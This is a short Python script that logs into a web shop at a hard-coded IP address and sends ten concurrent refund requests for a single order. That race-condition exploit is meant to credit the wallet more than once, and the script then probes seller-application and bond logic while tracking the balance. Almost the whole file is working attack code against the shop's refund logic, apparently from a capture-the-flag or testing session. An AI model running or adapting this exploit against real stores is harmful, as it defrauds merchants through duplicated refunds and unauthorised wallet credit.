import urllib.request, urllib.error, urllib.parse, http.cookiejar, re, json, time, concurrent.futures as cf
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
import re as _re
email,pw=_re.search(r'[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+', open('/tmp/new_email.txt').read()).group(0), 'Test1234!'
cj=http.cookiejar.CookieJar(); op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
op.open(urllib.request.Request(B+"/signin", data=urllib.parse.urlencode({"email":email,"password":pw}).encode(), headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"}), timeout=20).read()
lsid={c.name:c.value for c in cj}['lsid']
H={"User-Agent":UA,"Cookie":"lsid="+lsid,"Content-Type":"application/json"}
def get(p):
    r=urllib.request.Request(B+p, headers={"User-Agent":UA,"Cookie":"lsid="+lsid})
    with urllib.request.urlopen(r, timeout=20) as resp: return resp.read().decode()
acct=get('/account')
oid=re.search(r'#([0-9a-f]{12})', acct).group(1)
wal=re.search(r'id="wallet">\$(\d+)', acct).group(1)
print("fresh wallet", wal, "order", oid)
time.sleep(0.4)
# race refund 10
def ref(i):
    r=urllib.request.Request(B+"/api/refund", data=json.dumps({"orderId":oid}).encode(), headers=H)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.read().decode()[:80]
    except Exception as e: return "ERR "+str(e)[:60]
with cf.ThreadPoolExecutor(max_workers=10) as ex:
    res=list(ex.map(ref, range(10)))
print("refund results:", res[:10])
time.sleep(0.5)
acct=get('/account'); print("after race wallet:", re.search(r'id="wallet">\$(\d+)', acct).group(1))
time.sleep(0.3)
# check order status
print("order line in account page:", [l.strip()[:200] for l in acct.splitlines() if oid in l][:3])
time.sleep(0.4)
# apply
r=urllib.request.Request(B+"/api/seller/apply", data=json.dumps({"store":"WalletTestStore","profile":{"description":"probe"}}).encode(), headers=H)
try:
    with urllib.request.urlopen(r, timeout=20) as resp: print("apply:", resp.read().decode()[:200])
except urllib.error.HTTPError as e: print("apply err", e.code, e.read().decode()[:200])
time.sleep(0.5)
acct2=get('/account'); print("after apply wallet:", re.search(r'id="wallet">\$(\d+)', acct2).group(1))
print("account diff lines:", [l.strip()[:160] for l in acct2.splitlines() if ('bond' in l.lower() or 'bond' in l.lower() or 'seller' in l.lower())][:5])
